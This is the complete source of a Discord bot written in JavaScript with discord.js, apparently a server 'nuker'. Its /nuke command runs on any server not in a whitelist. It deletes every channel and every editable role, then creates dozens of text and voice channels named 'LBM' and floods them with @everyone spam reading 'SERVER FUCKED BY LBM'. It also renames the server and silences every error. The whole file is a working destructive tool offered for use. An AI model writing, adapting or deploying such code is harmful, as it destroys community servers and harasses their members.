    const { Client, GatewayIntentBits, ChannelType, REST, Routes } = require('discord.js');

const client = new Client({
    intents: [
        GatewayIntentBits.Guilds,
        GatewayIntentBits.GuildMessages,
        GatewayIntentBits.MessageContent
    ],
    rest: {
        timeout: 60000,
        retries: 0
    }
});
// Здесь добавляете, какой именно сервер вайтлистнуть
const whitelist = [
    '123456789012345678',
    '987654321098765432'
];


// Ваш текст для спама
const spamText = `@everyone 💀 **SERVER FUCKED BY LBM** 💀
@everyone @here`;

client.on('ready', async () => {
    const rest = new REST({ version: '10' }).setToken(process.env.TOKEN);

    try {
        await rest.put(
            Routes.applicationCommands(client.user.id),
            { body: [{
                name: 'nuke'
            }] }
        );
    } catch (error) {
    }
});

client.on('interactionCreate', async (interaction) => {
    if (!interaction.isCommand()) return;

    if (interaction.commandName === 'nuke') {
        const guild = interaction.guild;

        if (whitelist.includes(guild.id)) {
            return;
        }


        try {
            const channels = await guild.channels.fetch();
            const deletePromises = [];

            channels.forEach(channel => {
                deletePromises.push(channel.delete().catch(() => {}));
            });

            await Promise.allSettled(deletePromises);

            const roles = await guild.roles.fetch();
            roles.forEach(role => {
                if (!role.managed && role.id !== guild.id && role.editable) {
                    role.delete().catch(() => {});
                }
            });

            const textChannels = [];

            for (let i = 0; i < 60; i++) {
                const channel = await guild.channels.create({
                    name: 'LBM',
                    type: ChannelType.GuildText
                });
                textChannels.push(channel);

                for (let j = 0; j < 50; j++) {
                    channel.send(spamText).catch(() => {});
                }
            }

            for (let i = 0; i < 40; i++) {
                await guild.channels.create({
                    name: 'LBM',
                    type: ChannelType.GuildVoice
                });
            }

            for (let i = 0; i < 20; i++) {
                guild.roles.create({
                    name: 'LBM',
                    color: 'RANDOM',
                    permissions: []
                }).catch(() => {});
            }

            await guild.setName('Fucked by LBM').catch(() => {});

            await guild.members.me.setNickname('lbmT').catch(() => {});

            setTimeout(() => {
                textChannels.forEach(channel => {
                    for (let i = 0; i < 30; i++) {
                        channel.send(spamText).catch(() => {});
                    }
                });
            }, 3000);

        } catch (error) {
        }
    }
});

client.on('error', (error) => {});
process.on('unhandledRejection', (error) => {});
process.on('uncaughtException', (error) => {});

client.login('token');
